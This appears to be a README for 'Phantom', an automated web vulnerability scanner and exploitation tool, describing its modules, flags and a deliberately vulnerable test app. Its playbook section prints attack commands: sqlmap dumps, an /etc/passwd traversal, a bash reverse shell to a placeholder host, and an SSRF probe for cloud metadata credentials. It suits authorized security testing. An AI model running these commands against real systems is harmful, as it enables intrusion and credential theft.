<div align="center">

# ⚡ PHANTOM

**Autonomous web vulnerability discovery, exploitation & reporting — in a single file.**

[![Python](https://img.shields.io/badge/python-3.9%2B-blue.svg)](https://www.python.org/)
[![Version](https://img.shields.io/badge/version-0.2.0-orange.svg)]()
[![License](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
[![PRs](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)]()

*Recon → Crawl → Fuzz → Exploit → Report → **Exploitation Playbook**. One command.*

<img src="assets/banner.png" alt="Phantom — autonomous web vulnerability discovery & exploitation" width="100%"/>

</div>

---

## ⚠️ Legal Disclaimer

> Phantom is a **dual-use security research tool** built for authorized penetration testing, bug-bounty recon, and CTF work. Only use it against systems **you own** or have **explicit written permission** to test. Unauthorized access to computer systems is a crime in most jurisdictions (CFAA, Computer Misuse Act, IT Act, etc.). The authors assume **no liability** for misuse.

---

## 📖 Table of Contents

- [What is Phantom?](#-what-is-phantom)
- [Why Phantom?](#-why-phantom)
- [What's New in v0.2.0](#-whats-new-in-v020)
- [Installation](#-installation)
- [Quick Start](#-quick-start)
- [The Pipeline](#-the-pipeline)
- [Vulnerability Modules](#-vulnerability-modules)
- [Exploitation Playbook](#-exploitation-playbook)
- [Sample Report](#-sample-report)
- [CLI Reference](#-cli-reference)
- [Architecture](#-architecture)
- [Testing](#-testing)
- [Roadmap](#-roadmap)
- [FAQ](#-faq)
- [Contributing](#-contributing)
- [License](#-license)

---

## 🎯 What is Phantom?

Phantom is an **autonomous offensive-security scanner** that chains the full attack workflow into one command:

```
┌─────────┐   ┌────────┐   ┌──────────┐   ┌──────────┐   ┌─────────┐   ┌──────────┐
│  RECON  │ → │ CRAWL  │ → │  DIRB    │ → │  FUZZ    │ → │ REPORT  │ → │ PLAYBOOK │
│         │   │        │   │ (FP-kill)│   │ (11 mods)│   │ (md+json│   │ (next    │
└─────────┘   └────────┘   └──────────┘   └──────────┘   └─────────┘   └──────────┘
```

It fingerprints the stack, discovers hidden endpoints, mines parameters, hunts **eleven vulnerability classes**, audits WAF/headers/CORS, extracts secrets from JavaScript, and writes a severity-ranked markdown + JSON report **with a ready-to-run exploitation playbook** for every finding.

**No configuration. No YAML templates. No plugins.**

## 💥 Why Phantom?

| Tool | What it does | What it doesn't do |
|---|---|---|
| **nmap** | Port & service scan | Doesn't fuzz HTTP, doesn't report vulns |
| **nuclei** | Template-based checks | Needs 9,000 YAML templates; no chaining |
| **ffuf** | Fast fuzzing | Dumb — needs you to know what to look for |
| **sqlmap** | SQLi exploitation | Only SQLi, needs a URL handed to it |
| **Burp Pro** | Manual testing | $450/yr, GUI, not CI-friendly |
| **Phantom** | **Recon → fuzz → exploit → report → playbook** | **Still early — see roadmap** |

Phantom fills the gap between "I have a domain" and "I have a pentest report with next-step commands."

## 🆕 What's New in v0.2.0

- **Exploitation Playbook** — every finding comes with copy-paste `sqlmap`/`curl`/`gopher` commands for the next exploitation step
- **POST body fuzzing** — SQLi, XSS, and command injection via discovered HTML forms
- **OOB blind detection** — real collaborator infrastructure (webhook.site) for blind SSRF, no setup needed (`--oob`)
- **SSTI module** — math canary + RCE escalation (Jinja2, Twig, ERB, Java)
- **XXE module** — file read via XML entities, tests both raw XML POST and form inputs
- **WAF fingerprinting** — Cloudflare, AWS WAF, Akamai, Imperva, Sucuri, F5, ModSecurity, FortiWeb, Citrix, StackPath, Squid, Varnish
- **Security header audit** — HSTS, CSP, X-Frame-Options, X-Content-Type-Options, Referrer-Policy, Permissions-Policy
- **CORS misconfiguration** — arbitrary-origin reflection with credentials (account takeover)
- **JS secret extraction** — API keys, AWS keys, Stripe keys, GitHub tokens, Google keys, Slack tokens, private keys
- **Auth support** — `--cookie` and repeatable `--header` flags
- **JSON output** — machine-readable report for CI/CD pipelines (`--json report.json`)

## 📦 Installation

```bash
git clone https://github.com/prutxvi/phantom.git
cd phantom
pip3 install -r requirements.txt
```

Or directly:

```bash
pip3 install httpx beautifulsoup4
wget https://raw.githubusercontent.com/prutxvi/phantom/main/phantom.py
```

## 🚀 Quick Start

```bash
# Standard scan
python3 phantom.py https://example.com

# Full scan with OOB blind detection + JSON output
python3 phantom.py https://example.com --oob -o report.md --json report.json

# Authenticated scan through Burp
python3 phantom.py https://example.com \
  --cookie 'PHPSESSID=abc123' \
  --header 'X-API-Key: my-key' \
  --proxy http://127.0.0.1:8080

# Fast recon only (skip slow modules)
python3 phantom.py https://example.com --skip-dirb --skip-ssrf --skip-post
```

<img src="assets/terminal.png" alt="Phantom terminal output — live scan against a vulnerable target" width="100%"/>

## ⚙️ The Pipeline

<img src="assets/pipeline.png" alt="Phantom pipeline — recon, crawl, dirb, params, fuzz, report, playbook" width="100%"/>

### 1. Recon
- **Tech fingerprinting** — 20+ signatures (WordPress, Laravel, Django, Express, Next.js, Spring, Rails, Flask, Cloudflare, nginx, IIS, ...)
- **Sensitive path probing** — `.git/HEAD`, `.env`, `.aws/credentials`, `phpinfo.php`, `/actuator/heapdump`, `/swagger.json`, `/.DS_Store`, ...
- **robots.txt** parsing, **index form/link extraction**
- **crt.sh subdomain enumeration** — Certificate Transparency logs

### 2. Crawl
- Breadth-first crawl up to `--max-pages`
- Collects every URL with a query string
- Extracts every form (method + inputs) for POST fuzzing

### 3. Content Discovery (FP-killing dirb)
- 145 curated paths
- **False-positive kill**: every response is compared to a random 404 baseline (status + length + body hash). Identical → discarded.

### 4. Parameter Mining
- Probes 60 common parameter names against every discovered URL
- Flags any parameter that **changes the response** — these are the ones worth fuzzing

### 5. Vulnerability Hunting (11 modules)

## 🎯 Vulnerability Modules

| Module | Class | Technique | Severity |
|---|---|---|---|
| `SQLiModule` | SQL Injection | Error-based, time-based (SLEEP/pg_sleep/WAITFOR), boolean-based (1=1 vs 1=2) | HIGH / CRITICAL |
| `LFIModule` | Local File Inclusion | 8 traversal encodings + PHP wrappers (`php://filter`) | CRITICAL |
| `CmdIModule` | Command Injection | Error-based (`; id` → `uid=` in response), time-based (`sleep 5`, `ping -c 5`) | CRITICAL |
| `XSSModule` | Reflected XSS | Unique canary per request, unescaped + HTML-encoded reflection | HIGH |
| `OpenRedirectModule` | Open Redirect | 15 redirect param names, external canary domain | MEDIUM |
| `SSRFModule` | SSRF (in-band) | AWS (169.254.169.254) + GCP metadata, localhost ports, fetch-back confirmation | MEDIUM / CRITICAL |
| `SSRFModuleOOB` | Blind SSRF | **Real OOB callback** via webhook.site collaborator | CRITICAL |
| `SSTIModule` | Template Injection | Math canary (`{{7*7}}` → 49) + RCE escalation | HIGH / CRITICAL |
| `XXEModule` | XML External Entity | File read via `<!ENTITY>`, tests raw XML + form inputs | CRITICAL |
| `PostBodyFuzzer` | POST injection | SQLi / XSS / cmdi in discovered form bodies | HIGH / CRITICAL |
| `WAFDetector` | WAF fingerprint | 12 WAF/CDN signatures from headers + block pages | INFO |
| `SecurityHeaderAuditor` | Header audit | HSTS, CSP, X-Frame-Options, XCTO, RP, PP | LOW / HIGH |
| `CORSAuditor` | CORS misconfig | Arbitrary origin reflection with credentials | MEDIUM / HIGH |
| `JSParser` | JS secrets | API keys, AWS, Stripe, GitHub, Google, Slack, private keys | CRITICAL / INFO |

<img src="assets/modules.png" alt="Phantom vulnerability modules" width="100%"/>

## 🎯 Exploitation Playbook

Every finding ships with ready-to-run next-step commands:

```markdown
## 🎯 Exploitation Playbook

### sqli_error (2 findings)
```bash
sqlmap -u '/item?id=2%27' --batch --random-agent --threads=5
sqlmap -u '/item?id=2%27' --batch --dbms=sqlite --dump
```

### lfi (1 finding)
```bash
curl '/file?name=..%2F..%2F..%2F..%2Fetc%2Fpasswd' | grep -E 'root|shadow|env'
```

### cmdi (1 finding)
```bash
curl 'http://target/ping?host=%3B+id' # reverse shell: ; bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
```

### ssrf_internal (1 finding)
```bash
curl '/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F' \
  # then try /latest/meta-data/iam/security-credentials/
```
```

The playbook covers SQLmap invocations, reverse-shell one-liners, Redis gopher SSRF escalation, OAuth/SSO redirect chaining, and CORS exploitation JavaScript.

## 📄 Sample Report

<img src="assets/report.png" alt="Phantom report output — findings + exploitation playbook" width="100%"/>

```markdown
# ⚡ Phantom Report — http://target
**Generated:** 2026-12-05 21:39:26  |  **Findings:** 9 (C:2 H:5 M:2 L:0 I:0)

### [CRITICAL] cmdi
**URL:** http://target/ping?host=%3B+id
**Description:** Parameter 'host' — command injection
**Evidence:**
<pre>uid=1000(victim) gid=1000(victim) ...</pre>

### [CRITICAL] lfi
**URL:** /file?name=..%2F..%2F..%2F..%2Fetc%2Fpasswd
**Evidence:**
root:x:0:0:root:/root:/bin/bash

### [HIGH] sqli_error
**URL:** /item?id=1%27
**Evidence:**
unrecognized token: "'"
```

## 🛠 CLI Reference

| Flag | Default | Description |
|---|---|---|
| `--threads` | `30` | Concurrent requests |
| `--timeout` | `12` | Per-request timeout (seconds) |
| `--proxy` | none | HTTP proxy URL (Burp, mitmproxy) |
| `--max-pages` | `50` | Max pages crawled |
| `-o, --output` | auto | Markdown report path |
| `--json` | none | Also write JSON report |
| `--cookie` | none | Session cookie (`'PHPSESSID=abc'`) |
| `--header` | none | Extra header, repeatable (`'X-API-Key: foo'`) |
| `--oob` | off | Enable OOB collaborator for blind SSRF |
| `--skip-dirb` | off | Skip content discovery |
| `--skip-ssrf` | off | Skip in-band SSRF module |
| `--skip-post` | off | Skip POST form fuzzing |
| `--skip-ssti` | off | Skip SSTI module |
| `--skip-xxe` | off | Skip XXE module |
| `--skip-js` | off | Skip JS secret extraction |

## 🏗 Architecture

<img src="assets/architecture.png" alt="Phantom architecture — 23 classes, one file" width="100%"/>

```
phantom.py
├── HttpClient              async httpx wrapper (proxy, TLS-skip, custom headers/cookie)
├── Findings                dedup store (class + URL + evidence hash)
├── Recon                   fingerprint, sensitive paths, crt.sh, robots, forms
├── Crawler                 BFS crawl, param URL + form collection
├── ContentDiscovery        FP-killing dirb
├── ParamMiner              hidden-param discovery via response diffing
├── SQLiModule              error / time / boolean SQLi
├── LFIModule               traversal + PHP wrappers
├── CmdIModule              error-based + time-based command injection
├── XSSModule               canary-based reflected XSS
├── OpenRedirectModule      canary-based open redirect
├── SSRFModule              metadata + internal-port SSRF (in-band)
├── SSRFModuleOOB           blind SSRF via webhook.site collaborator
├── SSTIModule              math canary + RCE escalation
├── XXEModule               file read via XML entities
├── PostBodyFuzzer          SQLi/XSS/cmdi in POST bodies
├── WAFDetector             12 WAF/CDN fingerprints
├── SecurityHeaderAuditor   6 security headers
├── CORSAuditor             origin reflection with credentials
├── JSParser                endpoint + secret extraction from JS
├── ExploitPlaybook         per-finding next-step commands
├── ReportV2                markdown + JSON renderer
└── Phantom                 orchestrator
```

Every module takes `(http, findings)` and exposes `await run(urls)`. Adding a new vulnerability class is one class + one line in the orchestrator + one entry in the playbook.

## 🧪 Testing

Phantom ships with a deliberately vulnerable target app:

```bash
# Terminal 1
python3 vuln_target.py

# Terminal 2
python3 phantom.py http://127.0.0.1:8765 --oob -o report.md --json report.json
cat report.md
```

`vuln_target.py` exposes:
- SQLi (`/item?id=`) — SQLite, string-interpolated
- LFI (`/file?name=`) — unsanitized `open()`
- Reflected XSS (`/search?q=`)
- Open redirect (`/redirect?url=`)
- SSRF (`/fetch?url=`)
- Command injection (`/ping?host=`)

Expected result: **9 findings** (2 critical, 5 high, 2 medium) + playbook.

## 🗺 Roadmap

- [ ] LLM-written narrative reports + finding chaining ("SSRF + internal Redis → try gopher RCE")
- [ ] Nuclei-template importer
- [ ] SARIF output for GitHub Security tab
- [ ] JS rendering (SPA crawling via Playwright)
- [ ] WAF bypass heuristics (encoding, case, HPP)
- [ ] CI mode (GitHub Action)
- [ ] Distributed scanning (multiple hosts)
- [ ] Auth: JWT refresh, CSRF token extraction, multi-step login flows

## ❓ FAQ

**Is this just another nuclei?**
No. Nuclei runs templates. Phantom *discovers* what to test — it mines parameters, kills dirb false-positives, chains recon → exploit → report → playbook in one run.

**Does it work on SPAs?**
Partially — it extracts JS endpoints and secrets, but doesn't render JS. See roadmap.

**Can I use it on bug bounties?**
Yes, within the program's scope. Most programs allow automated scanning but require rate limits. Use `--threads 5 --timeout 20` to be polite.

**What's OOB mode?**
`--oob` registers a webhook.site collaborator and injects its URL into every parameter. If the target makes an outbound request to it, you get a callback — this detects **blind** SSRF/XXE/RCE that never shows in the HTTP response.

**Why single-file?**
Zero-install. `wget` + `pip install httpx` and you're running. No venv, no docker, no config.

**Is it noisy?**
Yes — it's a scanner, not a stealth tool. WAFs will see it. For stealth work use Burp manually.

## 🤝 Contributing

PRs welcome. Add a vulnerability module by:

1. Creating a class with `async def run(self, urls)` and `_test_url(self, url)`.
2. Registering it in `Phantom.run()`.
3. Adding an entry to `ExploitPlaybook.PLAYBOOKS`.
4. Adding the class to this README's module table.

Please test against `vuln_target.py` before submitting.

## 📜 License

MIT — see [LICENSE](LICENSE).

---

<div align="center">

**⭐ Star this repo if Phantom saved you time.**

*Built for the offensive-security community.*

</div>
